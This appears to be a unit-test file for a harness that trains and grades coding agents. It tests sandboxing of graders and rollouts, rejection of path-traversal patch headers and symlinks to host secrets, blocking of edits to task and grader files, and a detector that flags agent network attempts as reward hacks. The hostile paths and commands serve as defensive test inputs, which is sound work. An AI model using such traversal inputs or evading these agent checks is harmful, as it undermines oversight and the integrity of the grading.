            extract_patch_touched_files,
            grade_swe_dir,
            save_clean_test_files,
        )
        from oca.proxy import _inspect_and_sanitize_tool_calls
        from oca.reward import detect_bash_hacks

        diff = (
            "--- a/tests/test_core.py\n"
            "+++ b/tests/test_core.py\n"
            "@@ -1 +1 @@\n-old\n+new\n"
            "--- /dev/null\n"
            "+++ b/tests/test_new_case.py\n"
            "@@ -0,0 +1 @@\n+def test_x(): pass\n"
        )
        existing, created = extract_patch_touched_files(diff)
        self.assertEqual(existing, ["tests/test_core.py"])
        self.assertEqual(created, ["tests/test_new_case.py"])

        with tempfile.TemporaryDirectory() as td:
            tdir = Path(td) / "task"
            gdir = Path(td) / "grader"
            (tdir / "tests").mkdir(parents=True)
            (tdir / "tests" / "test_core.py").write_text("old\n", encoding="utf-8")
            save_clean_test_files(tdir, gdir, diff)
            self.assertEqual((gdir / "clean_tests" / "tests" / "test_core.py").read_text(encoding="utf-8"), "old\n")

        unsafe_headers = (
            ("/dev/null", "b//tmp/victim"),
            ("/dev/null", "b/../../victim"),
            ("/dev/null", "b/C:/victim"),
            ("/dev/null", r"b/\\server\share\victim"),
            ("/dev/null", "b/tests//victim.py"),
            ("/dev/null", "b/tests/" + chr(1) + "victim.py"),
            ("a/../../victim", "b/tests/victim.py"),
        )
        for old_path, new_path in unsafe_headers:
            with self.subTest(old_path=old_path, new_path=new_path), self.assertRaises(PatchPathError):
                extract_patch_touched_files(f"--- {old_path}\n+++ {new_path}\n")

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            victim = root / "victim.py"
            work = root / "work"
            grader = root / "grader"
            victim.write_text("sentinel\n", encoding="utf-8")
            work.mkdir()
            grader.mkdir()
            (grader / "swe_spec.json").write_text(
                json.dumps({"fail_to_pass": ["test_x.py::test_x"], "pass_to_pass": []}), encoding="utf-8"
            )
            escaped = "/" + victim.as_posix().lstrip("/")
            (grader / "test_patch.diff").write_text(
                f"--- /dev/null\n+++ b/{escaped}\n@@ -0,0 +1 @@\n+deleted = True\n", encoding="utf-8"
            )
            verdict = grade_swe_dir(grader, work, allow_legacy=True)
            self.assertEqual(verdict["status"], "test_error")
            self.assertEqual(victim.read_text(encoding="utf-8"), "sentinel\n")

        # psf/requests reproduction must not trigger false bash_network_attempt, while curl/proxy still do
        self.assertIn("bash_network_attempt", detect_bash_hacks("python -c \"import requests; requests.get('http://.x')\""))
        self.assertEqual(detect_bash_hacks("python -c \"import requests; requests.get('http://.x')\"", allow_requests_lib=True), [])
        self.assertIn("bash_network_attempt", detect_bash_hacks("curl http://127.0.0.1:8000/v1/models", allow_requests_lib=True))

        # SWE-verified allows agent to write repro test under tests/, while still blocking TASK.md & grader/
        msg_test = {"tool_calls": [{"function": {"name": "edit", "arguments": json.dumps({"path": "tests/test_repro.py"})}}]}
        self.assertEqual(_inspect_and_sanitize_tool_calls(msg_test, protect_repo_tests=False), [])
        msg_task = {"tool_calls": [{"function": {"name": "edit", "arguments": json.dumps({"path": "TASK.md"})}}]}
        self.assertEqual(_inspect_and_sanitize_tool_calls(msg_task, protect_repo_tests=False), ["protected_file_edit"])

    def test_collect_unified_diff_and_swebench_predictions(self):
        from types import SimpleNamespace
        from oca.benchmarks.swe_verified import apply_patch_in_dir
        from oca.eval import export_swebench_predictions
        from oca.rollout import _collect_unified_diff

        with tempfile.TemporaryDirectory() as td:
            base_dir = Path(td) / "base"
            work_dir = Path(td) / "work"
            verify_dir = Path(td) / "verify"
            (base_dir / "pkg").mkdir(parents=True)
            (work_dir / "pkg").mkdir(parents=True)
            (verify_dir / "pkg").mkdir(parents=True)

            (base_dir / "TASK.md").write_text("problem\n", encoding="utf-8")
            (base_dir / "pkg" / "mod.py").write_text("def f(x):\n    return x\n", encoding="utf-8")
            (base_dir / "pkg" / "old.py").write_text("OLD = 1\n", encoding="utf-8")
            (verify_dir / "pkg" / "mod.py").write_text("def f(x):\n    return x\n", encoding="utf-8")
            (verify_dir / "pkg" / "old.py").write_text("OLD = 1\n", encoding="utf-8")

            (work_dir / "TASK.md").write_text("tampered\n", encoding="utf-8")
            (work_dir / "Django.egg-info").mkdir()
            (work_dir / "Django.egg-info" / "SOURCES.txt").write_text("huge\n" * 1000, encoding="utf-8")
            (work_dir / "pkg" / "mod.py").write_text("def f(x):\n    return x + 1\n", encoding="utf-8")
            (work_dir / "pkg" / "helper.py").write_text("VAL = 42\n", encoding="utf-8")

            task = SimpleNamespace(kind="swe_verified", task_dir=base_dir)
            patch = _collect_unified_diff(task, work_dir)
            self.assertNotIn("TASK.md", patch)
            self.assertNotIn("egg-info", patch)
            self.assertIn("diff --git a/pkg/mod.py b/pkg/mod.py", patch)
            self.assertIn("new file mode 100644", patch)
            self.assertIn("deleted file mode 100644", patch)

            ok, err = apply_patch_in_dir(verify_dir, patch)
            self.assertTrue(ok, f"git apply failed: {err}")
            self.assertEqual((verify_dir / "pkg" / "mod.py").read_text(encoding="utf-8"), "def f(x):\n    return x + 1\n")
            self.assertEqual((verify_dir / "pkg" / "helper.py").read_text(encoding="utf-8"), "VAL = 42\n")
            self.assertFalse((verify_dir / "pkg" / "old.py").exists())

            out_dir = Path(td) / "eval_out"
            recs = [
                {"task_id": "django__django-1", "seed": 101, "kind": "swe_verified", "model_patch": patch, "hack_flags": []},
                {"task_id": "django__django-2", "seed": 101, "kind": "swe_verified", "model_patch": patch, "hack_flags": ["safe_proxy_intercepted"]},
            ]
            written = export_swebench_predictions(recs, "soup", out_dir, [101])
            self.assertEqual(len(written), 1)
            rows = [json.loads(ln) for ln in written[0].read_text(encoding="utf-8").splitlines() if ln.strip()]
            self.assertEqual(len(rows), 2)
            self.assertEqual(rows[0]["instance_id"], "django__django-1")
            self.assertEqual(rows[0]["model_patch"], patch)
            self.assertEqual(rows[1]["instance_id"], "django__django-2")
            self.assertEqual(rows[1]["model_patch"], "")

            from oca.eval import prediction_export_counts
            from oca.rollout import PatchExportError
            with self.assertRaisesRegex(PatchExportError, "patch_too_large"):
                _collect_unified_diff(task, work_dir, max_chars=10)
            (work_dir / "pkg" / "helper.py").write_bytes(b"VAL = 42")
            (work_dir / "pkg" / "asset.dat").write_bytes(b"\x00\x02binary")
            exact = _collect_unified_diff(task, work_dir)
            self.assertIn("No newline at end of file", exact)
            self.assertIn("GIT binary patch", exact)
            recs[0]["patch_export_error"] = "patch_too_large"
            self.assertDictEqual(prediction_export_counts(recs), {"patch_too_large": 1, "flagged": 1})
            files = export_swebench_predictions(recs, "soup", out_dir, [101])
            self.assertTrue(all(not json.loads(row)["model_patch"] for row in files[0].read_text().splitlines()))

    @unittest.skipIf(os.name == "nt", "symlink creation is not reliably available on Windows CI")
    def test_workspace_snapshot_rejects_links_and_preserves_regular_files(self):
        from oca.rollout import WorkspaceCollectionError, _snapshot_workspace

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            work, safe = root / "work", root / "safe"
            (work / "pkg").mkdir(parents=True)
            (work / "TASK.md").write_text("spec\n", encoding="utf-8")
            (work / "solution.py").write_text("answer = 42\n", encoding="utf-8")
            (work / "pkg" / "module.py").write_text("VALUE = 1\n", encoding="utf-8")

            _snapshot_workspace(work, safe)
            self.assertEqual((safe / "solution.py").read_text(encoding="utf-8"), "answer = 42\n")
            self.assertEqual((safe / "pkg" / "module.py").read_text(encoding="utf-8"), "VALUE = 1\n")

            external = root / "host-secret"
            external.write_text("do-not-collect\n", encoding="utf-8")
            (work / "solution.py").unlink()
            (work / "solution.py").symlink_to(external)
            with self.assertRaisesRegex(WorkspaceCollectionError, r"unsupported_symlink: solution\.py"):
                _snapshot_workspace(work, root / "unsafe-single")
            self.assertFalse((root / "unsafe-single" / "solution.py").exists())

            (work / "solution.py").unlink()
            (work / "solution.py").write_text("answer = 42\n", encoding="utf-8")
            (work / "pkg" / "linked.py").symlink_to(external)
            with self.assertRaisesRegex(WorkspaceCollectionError, r"unsupported_symlink: pkg/linked\.py"):
                _snapshot_workspace(work, root / "unsafe-repo")

            (work / "pkg" / "linked.py").unlink()
            os.mkfifo(work / "pkg" / "pipe.py")
            with self.assertRaisesRegex(WorkspaceCollectionError, r"unsupported_file: pkg/pipe\.py"):
                _snapshot_workspace(work, root / "unsafe-special")

    def test_eval_cache_rejects_stale_legacy_and_changed_adapter(self):
        from types import SimpleNamespace
        from oca.eval import eval_arm
        from oca.provenance import fingerprint, tree_fingerprint

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "same").mkdir()
            adapter = root / "adapter"
            adapter.mkdir()
            weights = adapter / "adapter_model.safetensors"
            rec = root / "same" / "ev-same-demo-s101.json"
            weights.write_bytes(b"old")
            identity = fingerprint(["opencode", tree_fingerprint(adapter)])
            trial = {"trial_id": rec.stem, "task_id": "demo", "seed": 101, "kind": "repo_pytest",
                     "grade": {"status": "pass"}, "turns": []}

            def cached(identity):
                return asyncio.run(eval_arm("http://127.0.0.1:0", 0, "same", "policy",
                                            [SimpleNamespace(id="demo")], [101], root, 1, {},
                                            identity=identity, cache_only=True))

            rec.write_text(json.dumps(trial), encoding="utf-8")
            with self.assertRaisesRegex(ValueError, r"stale.*missing"):
                cached(identity)
            rec.write_text(json.dumps({**trial, "eval_fingerprint": identity}), encoding="utf-8")
            self.assertEqual(cached(identity)[0]["eval_fingerprint"], identity)
            weights.write_bytes(b"new")
            with self.assertRaisesRegex(ValueError, r"stale.*missing"):
                cached(fingerprint(["opencode", tree_fingerprint(adapter)]))
            with self.assertRaisesRegex(ValueError, r"stale.*missing"):
                cached(fingerprint(["pi", tree_fingerprint(adapter)]))

    def test_frozen_training_pool_requires_exact_ids(self):
        from oca.tasks import Task, frozen_training_pool

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            file = root / "pool.json"
            file.write_text(json.dumps({"n_tasks": 2, "informative_task_ids": ["two", "one"]}), encoding="utf-8")
            one = Task("one", "train", root, root)
            two = Task("two", "train", root, root)
            with patch("oca.tasks.load", return_value=[one]):
                with self.assertRaisesRegex(ValueError, "missing or invalid 1/2 tasks: two"):
                    frozen_training_pool(file, True)
            with patch("oca.tasks.load", return_value=[one, two]):
                self.assertEqual(frozen_training_pool(file, False), [two, one])
            file.write_text('["one", "one"]', encoding="utf-8")
            with self.assertRaisesRegex(ValueError, "unique task IDs"):
                frozen_training_pool(file, False)

    def test_resume_ignores_partial_checkpoint_and_keeps_matching_state(self):
        from oca.checkpoint import COMPLETE, STATE, publish_checkpoint, resume_checkpoint

        with tempfile.TemporaryDirectory() as td:
            root = Path(td) / "checkpoints"
            first, partial = root / "step_009", root / "step_010"
            for directory in (first, partial):
                directory.mkdir(parents=True)
                for name in (STATE, "adapter_config.json", "adapter_model.safetensors"):
                    (directory / name).write_bytes(b"data")
            publish_checkpoint(first, 9, "a", {"step": 9})
            self.assertFalse((partial / COMPLETE).exists())
            self.assertEqual(resume_checkpoint(root, "a", True), (first, 9))
            with self.assertRaisesRegex(ValueError, "does not match"):
                resume_checkpoint(root, "b", True)
            publish_checkpoint(partial, 10, "a", {"step": 10})
            self.assertEqual(resume_checkpoint(root, "a", True), (partial, 10))
            self.assertFalse((first / STATE).exists())

    def test_suite_bootstrap_clusters_repeated_tasks(self):
        from oca.compare_suites import suite_mean_delta

        def report(harness):
            return {"split": "heldout", "harness": harness, "base_model_identity": {"model": "base"},
                    "base_missing_or_errored": 0, "expected_trials": 2,
                    "comparisons": {"soup": {"paired_trials": 2, "missing_or_errored_trials": 0,
                                             "adapter_sha256": "digest",
                                             "task_deltas_by_id": {"a": 0.0, "b": 1.0}}}}
        pi = report("pi")
        mini = report("mini_swe")
        first = suite_mean_delta([pi], "soup", 1000)
        both = suite_mean_delta([pi, mini], "soup", 1000)
        self.assertEqual(both["n_tasks"], 2)
        self.assertEqual(both["delta_pass_at_1_pp"], 50.0)
        self.assertEqual(both["delta_pass_at_1_ci95_pp"], first["delta_pass_at_1_ci95_pp"])

    def test_verified_grader_includes_regressions_beyond_historical_cap(self):
        _require_live_grader_sandbox(self)
        from oca.benchmarks.swe_verified import grade_swe_dir

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            grader, work = root / "grader", root / "work"
            grader.mkdir()
            work.mkdir()
            regressions = [f"test_regression.py::test_r{i}" for i in range(27)]
            (grader / "swe_spec.json").write_text(json.dumps({
                "fail_to_pass": ["test_regression.py::test_fix"], "pass_to_pass": regressions,
            }), encoding="utf-8")
            checks = "".join(f"def test_r{i}():\n    assert {i} < 26\n\n" for i in range(27))
            (work / "test_regression.py").write_text(checks + "def test_fix():\n    assert True\n", encoding="utf-8")
            result = grade_swe_dir(grader, work, timeout=15, allow_legacy=True)
            self.assertEqual((result["status"], result["passed"], result["total"]), ("fail", 27, 28), result)

    def test_required_rollout_isolation_rejects_missing_bubblewrap(self):
        from oca.rollout import build_bwrap_cmd, rollout_isolation

        with patch("oca.rollout.probe_bwrap", return_value=False):
            with self.assertRaisesRegex(RuntimeError, "requires working Linux bubblewrap"):
                rollout_isolation({"rollout": {"require_bwrap": True}})
            self.assertFalse(rollout_isolation({"rollout": {"require_bwrap": False}})[0])

        with patch("oca.rollout.probe_bwrap", return_value=True), \
             patch("oca.rollout.probe_bwrap_net", return_value=False):
            with self.assertRaisesRegex(RuntimeError, "requires bubblewrap network namespaces"):
                rollout_isolation({"rollout": {"require_bwrap": True}})

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            work, home = root / "repo", root / "home"
            work.mkdir()
            home.mkdir()
            socket_path = home / "proxy.sock"
            real_exists = os.path.exists
            has_host_py3 = real_exists("/usr/local/bin/python3") or real_exists("/usr/bin/python3")
            with patch(
                "oca.rollout.os.path.exists",
                side_effect=real_exists if has_host_py3 else (lambda p: p == "/usr/bin/python3" or real_exists(p)),
            ):
                wrapped = build_bwrap_cmd(["/bin/echo", "ok"], work, home, socket_path)
            self.assertIn("--unshare-net", wrapped)
            self.assertIn(wrapped[wrapped.index("--") + 1], ("/usr/local/bin/python3", "/usr/bin/python3"))
            self.assertEqual(wrapped[-4:], [str(socket_path), "8198", "/bin/echo", "ok"])

    @unittest.skipIf(os.name == "nt", "AF_UNIX stream server requires POSIX asyncio loop")
    def test_trial_unix_socket_is_route_bound(self):
        async def _check():
            with tempfile.TemporaryDirectory() as td:
                socket_path = Path(td) / "trial.sock"
                proxy = await CaptureProxy(
                    "http://127.0.0.1:1",
                    {"temperature": 0.8, "top_p": 1.0, "max_output_tokens_per_call": 16},
                ).start(port=0)
                try:
                    proxy.register("allowed", "base", 1, {"max_model_calls": 1, "max_output_tokens_per_trial": 16})
                    proxy.register("sibling", "base", 2, {"max_model_calls": 1, "max_output_tokens_per_trial": 16})
                    await proxy.bind_trial_socket("allowed", socket_path)
                    connector = UnixConnector(path=str(socket_path))
                    async with ClientSession(connector=connector) as session:
                        async with session.get("http://localhost/t/allowed/v1/models") as response:
                            self.assertEqual(response.status, 200)
                        async with session.get("http://localhost/t/sibling/v1/models") as response:
                            self.assertEqual(response.status, 404)
                finally:
                    await proxy.release_trial_socket("allowed")
                    await proxy.close()

        asyncio.run(_check())

    def test_grader_sandbox_command_closes_host_boundaries(self):
        import oca.grade as grade_mod

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            workspace = root / "workspace"
            runtime = root / "runtime"
            python = runtime / "bin" / "python"
            workspace.mkdir()
            python.parent.mkdir(parents=True)
            python.write_bytes(b"python")
            completed = subprocess.CompletedProcess(
                [], 0, b"ok", grade_mod._SANDBOX_READY + b"child stderr",
            )
            with patch.object(grade_mod.sys, "platform", "linux"), \
                 patch.object(grade_mod.shutil, "which", return_value="/usr/bin/bwrap"), \
                 patch.object(grade_mod, "_grader_runtime_roots", return_value=[Path("/usr")]), \
                 patch.object(grade_mod, "_run_supervised", return_value=completed) as run:
                proc = grade_mod._run_in_grader_sandbox(
                    python, ["-m", "pytest"], workspace=workspace,
                    env={"PYTHONPATH": "/workspace"}, timeout=7, cpu_seconds=5,
                    venv_dir=runtime,
                )

            command = run.call_args.args[0]
            for boundary in (
                "--unshare-user", "--unshare-pid", "--unshare-ipc", "--unshare-net",
                "--unshare-uts", "--cap-drop", "--proc", "--dev", "--tmpfs",
            ):
                self.assertIn(boundary, command)
            self.assertEqual(command.count("--bind"), 1)
            bind_at = command.index("--bind")
            self.assertEqual(command[bind_at + 1:bind_at + 3], [str(workspace.resolve()), "/workspace"])
            self.assertIn(["--ro-bind", str(runtime.resolve()), "/opt/oca-python"],
                          [command[i:i + 3] for i in range(len(command) - 2)])
            self.assertNotIn("/", [command[i + 1] for i, value in enumerate(command[:-1]) if value == "--ro-bind"])
            self.assertIn("prctl(38, 1, 0, 0, 0)", grade_mod._SANDBOX_RUNNER)
            self.assertEqual(run.call_args.kwargs["env"]["HOME"], "/home/grader")
            self.assertEqual(run.call_args.kwargs["env"]["VIRTUAL_ENV"], "/opt/oca-python")
            self.assertEqual(proc.stderr, b"child stderr")

    def test_grader_missing_sandbox_fails_without_host_execution(self):
        import oca.grade as grade_mod

        with tempfile.TemporaryDirectory() as td:
            grader = Path(td)
            (grader / "cases.json").write_text(json.dumps({
                "function": "add", "cases": [{"id": "one", "args": [1, 2], "value": 3}],
            }), encoding="utf-8")
            with patch.object(grade_mod.sys, "platform", "linux"), \
                 patch.object(grade_mod.shutil, "which", return_value=None), \
                 patch.object(grade_mod.subprocess, "run") as host_run:
                result = grade_mod.grade_source(grader, "def add(a, b): return a + b")
            self.assertEqual(result["status"], "test_error")
            self.assertTrue(result["grade_infra_error"])
            self.assertIn("grader sandbox unavailable", result["detail"])
            host_run.assert_not_called()

    def test_single_file_grading_preserves_results_through_sandbox(self):
        import oca.grade as grade_mod

        with tempfile.TemporaryDirectory() as td:
            grader = Path(td)
            (grader / "cases.json").write_text(json.dumps({
                "function": "add", "cases": [{"id": "one", "args": [1, 2], "value": 3}],
            }), encoding="utf-8")
            completed = subprocess.CompletedProcess([], 0, b'[{"value": 3}]', b"")
            with patch.object(grade_mod, "_run_in_grader_sandbox", return_value=completed) as sandbox:
                result = grade_mod.grade_source(grader, "def add(a, b): return a + b")
            self.assertEqual((result["status"], result["passed"], result["total"]), ("pass", 1, 1))
            self.assertEqual(json.loads(sandbox.call_args.kwargs["input_data"])["inputs"], [[1, 2]])
            self.assertIn("/workspace/solution.py", sandbox.call_args.args[1])

    def test_repository_graders_preserve_results_through_sandbox(self):
        import oca.grade as grade_mod
        import oca.benchmarks.swe_verified as swe_mod

        completed = subprocess.CompletedProcess([], 0, b"1 passed in 0.01s\n", b"")
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            grader, work = root / "grader", root / "work"
            (grader / "tests_hidden").mkdir(parents=True)
            work.mkdir()
            (work / "module.py").write_text("VALUE = 1\n", encoding="utf-8")
            (grader / "tests_hidden" / "test_value.py").write_text(
                "from module import VALUE\ndef test_value(): assert VALUE == 1\n", encoding="utf-8",
            )
            with patch.object(grade_mod, "_run_in_grader_sandbox", return_value=completed) as sandbox:
                result = grade_mod.grade_repo(grader, work, allow_legacy=True)
            self.assertEqual((result["status"], result["passed"], result["total"]), ("pass", 1, 1))
            self.assertIn("/workspace/_oca_hidden_tests", sandbox.call_args.args[1])

            (grader / "swe_spec.json").write_text(json.dumps({
                "fail_to_pass": ["test_value.py::test_value"], "pass_to_pass": [],
            }), encoding="utf-8")
            (work / "test_value.py").write_text("def test_value(): assert True\n", encoding="utf-8")
            with patch.object(swe_mod, "_run_in_grader_sandbox", return_value=completed) as sandbox:
                result = swe_mod.grade_swe_dir(grader, work, allow_legacy=True)
            self.assertEqual((result["status"], result["passed"], result["total"]), ("pass", 1, 1))
            self.assertIn("test_value.py::test_value", sandbox.call_args.args[1])

    def test_rollout_resource_profile_bounds_default_concurrency(self):
        from oca import CONFIG
        from oca.rollout import _resource_profile, _validate_resource_budget

        profile = _resource_profile(CONFIG)
        _validate_resource_budget(profile, CONFIG["rollout"]["concurrency"])
        with self.assertRaisesRegex(RuntimeError, "exceeds aggregate memory budget"):
            _validate_resource_budget(profile, CONFIG["rollout"]["concurrency"] + 1)
        with self.assertRaisesRegex(RuntimeError, "requires a fail-closed"):
            _resource_profile({"rollout": {}})

    def test_rollout_pipe_capture_retains_bounded_tail(self):
        from oca.rollout import _drain_bounded

        async def capture():
            stream = asyncio.StreamReader()
            stream.feed_data(b"x" * 200 + b"\n{\"event\": true}\n")
            stream.feed_eof()
            return await _drain_bounded(stream, max_bytes=32, max_line_bytes=64)

        result = asyncio.run(capture())
        self.assertTrue(result["truncated"])
        self.assertLessEqual(len(result["data"]), 32)
        self.assertTrue(result["data"].endswith(b'{"event": true}\n'))
        self.assertEqual(result["json_events"], 1)

    @unittest.skipUnless(HAS_TORCH, "torch required for LM-head integration check")
    def test_lm_head_chunk_gradients_match_full_trajectory_objective(self):
        import copy
        from types import SimpleNamespace
        from oca.train import _chunked_segment_loss_backward, gspo_trajectory_state

        class Backbone(torch.nn.Embedding):
            def forward(self, input_ids, use_cache=False):
                return SimpleNamespace(last_hidden_state=super().forward(input_ids).cumsum(dim=1))

        class TinyModel(torch.nn.Module):
            def __init__(self):
                super().__init__()
                self.model = Backbone(13, 5)
                self.lm_head = torch.nn.Linear(5, 13, bias=False)

        torch.manual_seed(5)
        actual = TinyModel()
        reference = copy.deepcopy(actual)
        segments = [
            {"input_ids": [1, 2, 3, 4], "target_positions": [0, 1, 2], "target_ids": [2, 3, 4], "adv": 0.75},
            {"input_ids": [5, 6, 7], "target_positions": [0, 1], "target_ids": [6, 7], "adv": 0.75},
        ]
        logps = []
        for seg in segments:
            hidden = reference.model(torch.tensor([seg["input_ids"]])).last_hidden_state[0]
            logits = reference.lm_head(hidden[seg["target_positions"]])
            current = logits.log_softmax(dim=-1).gather(1, torch.tensor(seg["target_ids"])[:, None]).squeeze(1)
            seg["hf_old_lp"] = seg["old_logps"] = (current.detach() - 0.002).tolist()
            logps.append(current)
        cur = torch.cat(logps)
        old = torch.tensor([lp for seg in segments for lp in seg["hf_old_lp"]])
        loss = -0.75 * (cur - old).mean().exp()
        loss.backward()
        state = gspo_trajectory_state(segments, [x.detach().tolist() for x in logps], {})
        self.assertTrue(state[1])
        for seg in segments:
            _chunked_segment_loss_backward(actual, seg, 1.0, float(cur.numel()), "gspo", {}, 1, gspo_state=state)
        for p, expected in zip(actual.parameters(), reference.parameters(), strict=True):
            torch.testing.assert_close(p.grad, expected.grad, atol=1e-6, rtol=1e-6)

    def test_portable_path_and_tool_resolution(self):
        import os
        from unittest.mock import patch
        from oca.paths import (
            default_swe_mirrors_dir,
            default_swe_venvs_dir,
            is_local_model_dir,
            resolve_model_path,
            resolve_tool_bin,
        )

        with tempfile.TemporaryDirectory(prefix="oca-paths-") as td:
            home = Path(td)
            custom_pi = home / "tools" / "pi" / "bin" / "pi"
            custom_pi.parent.mkdir(parents=True, exist_ok=True)
            custom_pi.write_text("#!/bin/sh\n", encoding="utf-8")
            local_model = home / "models" / "qwen35-9b"
            local_model.mkdir(parents=True, exist_ok=True)

            env = {k: v for k, v in os.environ.items() if not k.startswith(("OCA_", "PI_BIN", "OPENCODE_BIN"))}
            env["OCA_HOME"] = str(home)
            with patch.dict(os.environ, env, clear=True):
                self.assertEqual(default_swe_venvs_dir(), home / "swe_venvs")
                self.assertEqual(default_swe_mirrors_dir(), home / "swe_mirrors")
                resolved_model = resolve_model_path({"model": {"id": "Qwen/Qwen3.5-9B", "local_path": ""}})
                self.assertEqual(resolved_model, str(local_model))
                self.assertTrue(is_local_model_dir(resolved_model))

                # If local cache does not exist, fall back cleanly to HF Hub ID
                local_model.rmdir()
                hub_model = resolve_model_path({"model": {"id": "Qwen/Qwen3.5-9B", "local_path": ""}})
                self.assertEqual(hub_model, "Qwen/Qwen3.5-9B")
                self.assertFalse(is_local_model_dir(hub_model))

                # Tool resolution picks up OCA_HOME/tools/<tool>/bin/<exe> without hardcoded /content paths
                with patch("oca.paths.shutil.which", return_value=None):
                    self.assertEqual(resolve_tool_bin("pi", "pi", {"pi": {"bin": ""}}, "PI_BIN"), str(custom_pi))

    def test_gpu_setup_refuses_root_before_registry_installs(self):
        script = (Path(__file__).resolve().parents[1] / "scripts" / "setup_gpu.sh").read_text(encoding="utf-8")
        guard_at = script.index("if (( EUID == 0 )); then")
        refusal_at = script.index("Refusing to install registry packages as root", guard_at)
        exit_at = script.index("exit 1", refusal_at)
        for install_command in (" -m pip install", "npm install"):
            self.assertLess(exit_at, script.index(install_command))

    def test_mini_swe_version_probe_and_ephemeral_proxy_port(self):
        from aiohttp import ClientSession
        from oca.provenance import _NON_EXEC_MODULES, _probe_harness_version, tree_fingerprint
        from oca.proxy import CaptureProxy

        with tempfile.TemporaryDirectory() as td_bin:
            fake_mini = Path(td_bin) / "mini"
            fake_mini.write_text("#!/bin/sh\necho mini\n", encoding="utf-8")
            with patch("oca.provenance.version", return_value="2.0.0") as mock_ver, \
                 patch("oca.provenance.subprocess.run") as mock_run:
                self.assertEqual(_probe_harness_version("mini_swe", str(fake_mini)), "2.0.0")
                mock_ver.assert_called_once_with("mini-swe-agent")
                mock_run.assert_not_called()

        with tempfile.TemporaryDirectory() as td_bin:
            fake_mini = Path(td_bin) / "mini"
            fake_mini.write_text("#!/usr/bin/env python3\n", encoding="utf-8")
            with patch("oca.provenance.version") as mock_ver, \
                 patch("oca.provenance.subprocess.run") as mock_run:
                mock_run.return_value.returncode = 1
                with self.assertRaisesRegex(ValueError, "using launcher"):
                    _probe_harness_version("mini_swe", str(fake_mini))
                mock_ver.assert_not_called()
                self.assertEqual(mock_run.call_args.args[0][:2], ["/usr/bin/env", "python3"])

        with tempfile.TemporaryDirectory() as td:
            pkg = Path(td)
            (pkg / "eval.py").write_text("x = 1\n", encoding="utf-8")
            (pkg / "plots.py").write_text("plot = 1\n", encoding="utf-8")
            fp1 = tree_fingerprint(pkg, exclude=_NON_EXEC_MODULES)
            (pkg / "plots.py").write_text("plot = 2\n", encoding="utf-8")
            fp2 = tree_fingerprint(pkg, exclude=_NON_EXEC_MODULES)
            self.assertEqual(fp1, fp2)
            (pkg / "eval.py").write_text("x = 2\n", encoding="utf-8")
            self.assertNotEqual(fp1, tree_fingerprint(pkg, exclude=_NON_EXEC_MODULES))

        async def _check_port_zero():
            proxy = await CaptureProxy("http://127.0.0.1:1", {"temperature": 0.8, "top_p": 1.0,
                                                               "max_output_tokens_per_call": 16}).start(port=0)
            try:
                self.assertFalse(proxy.base.endswith(":0"), proxy.base)
                proxy.register("t1", "base", 1, {"max_model_calls": 1, "max_output_tokens_per_trial": 16})
                async with ClientSession() as session:
                    async with session.get(proxy.base + "/t/t1/v1/models") as resp:
                        self.assertEqual(resp.status, 200)
                        body = await resp.json()
                        self.assertEqual(body["data"][0]["id"], "policy")
            finally:
                await proxy.close()

        asyncio.run(_check_port_zero())

    def test_eval_engine_isolation_manifest_and_no_selective_reroll(self):
        from oca import CONFIG
        from oca.eval import cached_eval_record, validate_eval_out_dir
        from oca.provenance import engine_identity
        from oca.train import build_vllm_serve_spec

        cfg = json.loads(json.dumps(CONFIG))
        leaked_env = {"PATH": "/usr/bin", "VLLM_SERVER_DEV_MODE": "1", "VLLM_ALLOW_RUNTIME_LORA_UPDATING": "True"}
        with tempfile.TemporaryDirectory() as td:
            adapter = Path(td) / "soup"
            adapter.mkdir()
            cmd, env = build_vllm_serve_spec(
                "http://127.0.0.1:8000", cfg, role="eval", enable_sleep_mode=False,
                allow_runtime_lora=False, static_loras={"eval-soup": adapter}, base_env=leaked_env,
            )
            self.assertNotIn("VLLM_SERVER_DEV_MODE", env)
            self.assertNotIn("VLLM_ALLOW_RUNTIME_LORA_UPDATING", env)
            self.assertNotIn("--enable-sleep-mode", cmd)
            self.assertIn("--lora-modules", cmd)
            self.assertTrue(any(arg.startswith("eval-soup=") for arg in cmd))

            # Eval engine refuses sleep mode explicitly
            with self.assertRaisesRegex(ValueError, "never enable vLLM sleep"):
                build_vllm_serve_spec("http://127.0.0.1:8000", cfg, role="eval", enable_sleep_mode=True)

            # Engine identity separates eval vs train and static alias digests
            rt = {"packages": {"vllm": "0.17.0"}, "gpu": ["GPU0"]}
            e_train = engine_identity(cfg, {"repo": "m", "revision": "a" * 40}, rt, role="train", lora_mode="runtime")
            e_eval1 = engine_identity(cfg, {"repo": "m", "revision": "a" * 40}, rt, role="eval",
                                      lora_mode="static", static_loras={"eval-soup": "digest1"})
            e_eval2 = engine_identity(cfg, {"repo": "m", "revision": "a" * 40}, rt, role="eval",
                                      lora_mode="static", static_loras={"eval-soup": "digest2"})
            self.assertNotEqual(e_train, e_eval1)
            self.assertNotEqual(e_eval1, e_eval2)

            # Out-dir manifest mismatch fails closed
            out_dir = Path(td) / "eval_out"
            out_dir.mkdir()
            (out_dir / "run_manifest.json").write_text(json.dumps({"run_core_fingerprint": "fp-old"}), encoding="utf-8")
            validate_eval_out_dir(out_dir, "fp-old")
            with self.assertRaisesRegex(ValueError, "different evaluation run"):
                validate_eval_out_dir(out_dir, "fp-new")

            # Valid terminal timed_out trials (both pass and fail) are preserved identically; incomplete records rejected
            for status in ("pass", "fail"):
                p = out_dir / f"ev-base-demo-{status}.json"
                rec = {"trial_id": p.stem, "task_id": "demo", "seed": 101, "eval_fingerprint": "id1",
                       "timed_out": True, "grade": {"status": status}, "turns": []}
                p.write_text(json.dumps(rec), encoding="utf-8")
                loaded = cached_eval_record(p, "id1", "demo", 101)
                self.assertIsNotNone(loaded)
                self.assertTrue(loaded["timed_out"])
                self.assertEqual(loaded["grade"]["status"], status)
            p_bad = out_dir / "ev-base-demo-bad.json"
            p_bad.write_text(json.dumps({"trial_id": p_bad.stem, "task_id": "demo", "seed": 101,
                                         "eval_fingerprint": "id1"}), encoding="utf-8")
            self.assertIsNone(cached_eval_record(p_bad, "id1", "demo", 101))

